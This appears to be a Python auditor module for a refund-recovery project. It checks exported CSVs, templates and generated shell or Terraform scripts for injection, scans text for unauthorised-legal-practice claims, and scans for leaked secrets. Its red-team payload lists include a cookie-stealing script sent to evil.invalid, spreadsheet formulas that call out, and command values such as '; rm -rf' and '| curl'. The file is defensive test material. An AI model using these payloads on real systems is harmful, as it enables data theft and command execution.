#!/usr/bin/env python3
"""
Hostile AppSec & Zero-UPL Compliance Auditor for WISH-V2-C01 (Recover-AnyMoney).

Checks:
1. OWASP CSV Formula Injection across all exported dispute CSVs.
2. XSS payload neutralization across HTML/Markdown/text templates.
3. Shell & Terraform HCL command injection safety for cloud resource IDs.
4. Zero-UPL, Zero-Custody, and Zero-Contingency legal boundary audit.
5. Workspace isolation (zero off-limits host references) & secret-leak scanning.
"""

from __future__ import annotations

import csv
import io
import re
from dataclasses import dataclass, field
from pathlib import Path
from typing import Dict, Iterable, List, Sequence, Tuple

EXPEDITION_ROOT = Path(__file__).resolve().parents[3]
FORBIDDEN_HOST = "198.51.100.254"  # RFC 5737 TEST-NET-2 isolation sentinel

# Strict pure numeric check (signed integer or decimal only; no formulas like -2+3 or +1+1)
PURE_NUMBER_RE = re.compile(r"^-?\d+(?:\.\d+)?$")
# Formula prefixes dangerous in Excel, LibreOffice Calc, and Google Sheets
DANGEROUS_CSV_PREFIX_RE = re.compile(r"^[\x00-\x20]*[=+\-@\t\r\n]")
# Additional check for raw tab/CR/LF start before formula trigger
RAW_CONTROL_FORMULA_RE = re.compile(r"^[\t\r\n]")

# Hostile payloads injected during red-team tests
CSV_INJECTION_PAYLOADS: Tuple[str, ...] = (
    "=cmd|' /C calc'!A0",
    "+1+1+cmd|' /C calc'!A0",
    "-2+3+cmd|' /C calc'!A0",
    "@SUM(1+1)*cmd|' /C calc'!A0",
    "\t=1+1",
    "\r\n=HYPERLINK(\"https://evil.invalid\",\"Click\")",
    " =WEBSERVICE(\"https://evil.invalid/leak\")",
)

XSS_PAYLOADS: Tuple[str, ...] = (
    "<img src=x onerror=alert(1)>",
    "<script>fetch('https://evil.invalid?c='+document.cookie)</script>",
    "\"><svg/onload=alert('xss')>",
    "javascript:alert(document.domain)",
)

SHELL_HCL_INJECTION_PAYLOADS: Tuple[str, ...] = (
    "vol-0a1b2c3d4e5f60708; rm -rf /tmp/pwn",
    "vol-0a1b2c3d4e5f60708$(id)",
    "vol-0a1b2c3d4e5f60708`whoami`",
    'nat-0a1b2c3d4e5f60708" }\nresource "null_resource" "pwn" {\n  provisioner "local-exec" { command = "id" }\n} #',
    "eipalloc-0a1b2c3d4e5f60708 | curl https://evil.invalid",
)

RAW_XSS_PATTERNS: List[Tuple[str, re.Pattern[str]]] = [
    ("raw_script_tag", re.compile(r"<\s*script\b", re.I)),
    ("raw_img_onerror", re.compile(r"<\s*img\b[^>]*onerror\s*=", re.I)),
    ("raw_svg_onload", re.compile(r"<\s*svg\b[^>]*onload\s*=", re.I)),
    ("inline_event_handler", re.compile(r"<[^>]+on(?:error|load|click|mouseover|focus)\s*=", re.I)),
    ("raw_js_uri", re.compile(r"(?:href|src)\s*=\s*[\"']?\s*javascript:", re.I)),
]

# Forbidden affirmative UPL / Custody / Contingency claims.
# Negative / disclaimer statements ("NOT legal advice", "ZERO custody", "NO contingency fee")
# are explicitly excluded by context checking.
FORBIDDEN_UPL_CUSTODY_RULES: List[Tuple[str, re.Pattern[str], re.Pattern[str]]] = [
    (
        "upl_legal_representation",
        re.compile(
            r"\b(?:we\s+(?:legally\s+)?represent\s+you|acting\s+as\s+(?:your\s+)?(?:attorney|legal\s+counsel|lawyer)|"
            r"authorized\s+legal\s+representative|power\s+of\s+attorney|file\s+this\s+claim\s+on\s+your\s+behalf\s+as\s+(?:counsel|agent)|"
            r"constitutes\s+legal\s+advice|we\s+provide\s+legal\s+advice)\b",
            re.I,
        ),
        re.compile(r"\b(?:not|no|never|zero|without|do\s+not|does\s+not)\b", re.I),
    ),
    (
        "upl_public_adjuster_or_tax_preparer",
        re.compile(
            r"\b(?:licensed\s+public\s+adjuster|as\s+your\s+tax\s+preparer|licensed\s+collection(?:s)?\s+agency|"
            r"debt\s+collection\s+representation)\b",
            re.I,
        ),
        re.compile(r"\b(?:not|no|never|zero|without|non-)\b", re.I),
    ),
    (
        "fund_custody_claim",
        re.compile(
            r"\b(?:remit\s+(?:refund|funds|payment)\s+to\s+recover-anymoney|"
            r"we\s+(?:hold|collect|custody|escrow|receive)\s+(?:your\s+)?(?:recovered\s+)?funds|"
            r"held\s+in\s+(?:our\s+)?escrow|disburse\s+recovered\s+funds\s+from\s+our\s+account)\b",
            re.I,
        ),
        re.compile(r"\b(?:not|no|never|zero|\$0|do\s+not|does\s+not)\b", re.I),
    ),
    (
        "contingency_fee_claim",
        re.compile(
            r"\b(?:our\s+\d+%\s+contingency\s+fee|we\s+charge\s+(?:a\s+)?\d+%\s+(?:contingency|commission|cut)|"
            r"payable\s+as\s+a\s+percentage\s+of\s+recovered|retain\s+\d+%\s+of\s+(?:your\s+)?recovered)\b",
            re.I,
        ),
        re.compile(r"\b(?:not|no|never|zero|unlike|instead\s+of|replaces?)\b", re.I),
    ),
]

MANDATORY_WORKPAPER_DISCLAIMER_SIGNALS: List[Tuple[str, re.Pattern[str]]] = [
    ("deterministic_software_not_legal_advice", re.compile(r"(?:not\s+legal|non-legal|deterministic|reconciliation\s+software|informational\s+workpaper)", re.I)),
    ("buyer_self_submission_zero_custody", re.compile(r"(?:buyer|customer|account\s+holder|you)\s+.*(?:submit|direct|own\s+account)|zero\s+(?:fund\s+)?custody|\$0\s+custody", re.I)),
]

SECRET_SCAN_PATTERNS: List[Tuple[str, re.Pattern[str]]] = [
    ("aws_access_key_id", re.compile(r"\bAKIA[0-9A-Z]{16}\b")),
    ("github_pat", re.compile(r"\b(?:ghp|gho|ghu|ghs|ghr)_[A-Za-z0-9_]{30,}\b")),
    ("github_fine_pat", re.compile(r"\bgithub_pat_[A-Za-z0-9_]{30,}\b")),
    ("live_api_key", re.compile(r"\b(?:sk|rk|creem)_live_[A-Za-z0-9]{16,}\b")),
    ("private_key_pem", re.compile(r"-----BEGIN (?:RSA |EC |DSA |OPENSSH )?PRIVATE KEY-----")),
]


@dataclass
class SecurityFinding:
    category: str
    location: str
    detail: str
    snippet: str = ""


def audit_csv_for_formula_injection(csv_text: str, source_name: str = "dispute.csv") -> List[SecurityFinding]:
    """
    Parse a CSV string and flag any cell that could execute as a spreadsheet formula
    in Excel, LibreOffice Calc, or Google Sheets.
    """
    findings: List[SecurityFinding] = []
    reader = csv.reader(io.StringIO(csv_text))
    for row_idx, row in enumerate(reader, start=1):
        for col_idx, cell in enumerate(row, start=1):
            if cell == "":
                continue
            # Pure numbers (including negative decimals like -42.50) are safe numeric literals.
            if PURE_NUMBER_RE.match(cell.strip()) and not RAW_CONTROL_FORMULA_RE.match(cell):
                continue
            # Leading tab/CR/LF or leading formula trigger (=, +, -, @) possibly after whitespace
            if RAW_CONTROL_FORMULA_RE.match(cell) or DANGEROUS_CSV_PREFIX_RE.match(cell):
                findings.append(
                    SecurityFinding(
                        category="csv_formula_injection",
                        location=f"{source_name}:R{row_idx}C{col_idx}",
                        detail="Unneutralized spreadsheet formula trigger at start of CSV cell",
                        snippet=repr(cell[:80]),
                    )
                )
    return findings


def audit_text_for_raw_xss(text: str, source_name: str = "output") -> List[SecurityFinding]:
    """Flag any raw unescaped XSS HTML/JS tags or event handlers."""
    findings: List[SecurityFinding] = []
    for rule_name, pat in RAW_XSS_PATTERNS:
        for m in pat.finditer(text):
            findings.append(
                SecurityFinding(
                    category=f"xss_{rule_name}",
                    location=source_name,
                    detail=f"Raw unescaped XSS pattern '{rule_name}' detected",
                    snippet=text[max(0, m.start() - 15): m.end() + 30],
                )
            )
    return findings


def audit_remediation_script_for_injection(
    script_text: str, script_type: str = "shell", source_name: str = "remediation"
) -> List[SecurityFinding]:
    """
    Detect injected shell commands or Terraform HCL block breakouts inside generated
    remediation scripts.
    """
    findings: List[SecurityFinding] = []
    if script_type == "terraform":
        # Any injected null_resource, local-exec, or suspicious shell operators inside resource IDs
        if re.search(r'resource\s+"null_resource"', script_text):
            findings.append(
                SecurityFinding(
                    category="terraform_hcl_injection",
                    location=source_name,
                    detail="Injected null_resource block found in generated Terraform",
                    snippet="null_resource",
                )
            )
        if re.search(r"local-exec|rm\s+-rf|\$\(id\)|`whoami`", script_text):
            findings.append(
                SecurityFinding(
                    category="terraform_hcl_injection",
                    location=source_name,
                    detail="Injected command payload detected inside Terraform HCL",
                    snippet=script_text[:160],
                )
            )
    else:
        # Shell remediation script checks: look for injected command separators or subshells
        # on non-comment lines.
        for lineno, line in enumerate(script_text.splitlines(), start=1):
            stripped = line.strip()
            if not stripped or stripped.startswith("#"):
                continue
            for bad_tok, desc in (
                ("; rm -rf", "command_separator_rm"),
                ("$(id)", "command_substitution_id"),
                ("`whoami`", "backtick_subshell"),
                ("| curl ", "pipe_to_curl"),
                ("evil.invalid", "malicious_host_in_command"),
            ):
                if bad_tok in stripped:
                    findings.append(
                        SecurityFinding(
                            category=f"shell_injection_{desc}",
                            location=f"{source_name}:L{lineno}",
                            detail=f"Dangerous shell injection token '{bad_tok}' in executable line",
                            snippet=stripped[:120],
                        )
                    )
    return findings


def audit_zero_upl_compliance(
    text: str, source_name: str = "workpaper", require_disclaimers: bool = True
) -> List[SecurityFinding]:
    """
    Audit generated workpaper/template/UI text for Zero-UPL, Zero-Custody, and
    Zero-Contingency compliance.
    """
    findings: List[SecurityFinding] = []
    for rule_name, bad_pat, neg_pat in FORBIDDEN_UPL_CUSTODY_RULES:
        for m in bad_pat.finditer(text):
            # Look at 45 chars preceding the match for explicit negation/disclaimer
            prefix = text[max(0, m.start() - 45): m.start()]
            if neg_pat.search(prefix):
                continue
            findings.append(
                SecurityFinding(
                    category=f"compliance_{rule_name}",
                    location=source_name,
                    detail=f"Forbidden UPL/custody/contingency language matched: '{m.group(0)}'",
                    snippet=text[max(0, m.start() - 30): m.end() + 40],
                )
            )

    if require_disclaimers:
        for disc_name, disc_pat in MANDATORY_WORKPAPER_DISCLAIMER_SIGNALS:
            if not disc_pat.search(text):
                findings.append(
                    SecurityFinding(
                        category=f"compliance_missing_{disc_name}",
                        location=source_name,
                        detail=f"Missing mandatory Zero-UPL/Zero-Custody disclaimer ({disc_name})",
                    )
                )
    return findings


def audit_workspace_isolation_and_secrets(
    root: Path = EXPEDITION_ROOT,
    ignore_paths: Sequence[str] = ("engine/tests/redteam", ".git", "__pycache__", "node_modules"),
) -> List[SecurityFinding]:
    """
    Scan text files under the expedition root for forbidden off-limits hosts
    and hardcoded secrets/credentials.
    """
    findings: List[SecurityFinding] = []
    text_exts = {".py", ".js", ".ts", ".jsx", ".tsx", ".html", ".css", ".json", ".md", ".tf", ".sh", ".csv", ".txt", ".yml", ".yaml"}
    for p in root.rglob("*"):
        if not p.is_file():
            continue
        rel = str(p.relative_to(root))
        if any(rel.startswith(ig) or f"/{ig}/" in f"/{rel}/" for ig in ignore_paths):
            continue
        if p.suffix.lower() not in text_exts:
            continue
        if p.stat().st_size > 15 * 1024 * 1024:  # Skip huge >15MB raw data files
            continue
        content = p.read_text(encoding="utf-8", errors="replace")
        # Allow policy/audit docs mentioning the isolation prohibition itself
        if FORBIDDEN_HOST in content and rel not in ("WAR_ORDER.md", "receipts/audit_expedition.py", "RECEIPTS_LEDGER.md", "REDTEAM_REPORT.md"):
            for m in re.finditer(re.escape(FORBIDDEN_HOST), content):
                window = content[max(0, m.start() - 40): m.end() + 40]
                if not re.search(r"never\s+touch|forbidden|prohibit|off-limits|zero\s+ref", window, re.I):
                    findings.append(
                        SecurityFinding(
                            category="forbidden_host_reference",
                            location=rel,
                            detail=f"Forbidden host {FORBIDDEN_HOST} referenced in expedition file",
                            snippet=window,
                        )
                    )
        for sec_name, pat in SECRET_SCAN_PATTERNS:
            m = pat.search(content)
            if m:
                findings.append(
                    SecurityFinding(
                        category=f"secret_leak_{sec_name}",
                        location=rel,
                        detail=f"Potential hardcoded secret ({sec_name}) detected",
                        snippet=m.group(0)[:10] + "...[REDACTED]",
                    )
                )
    return findings
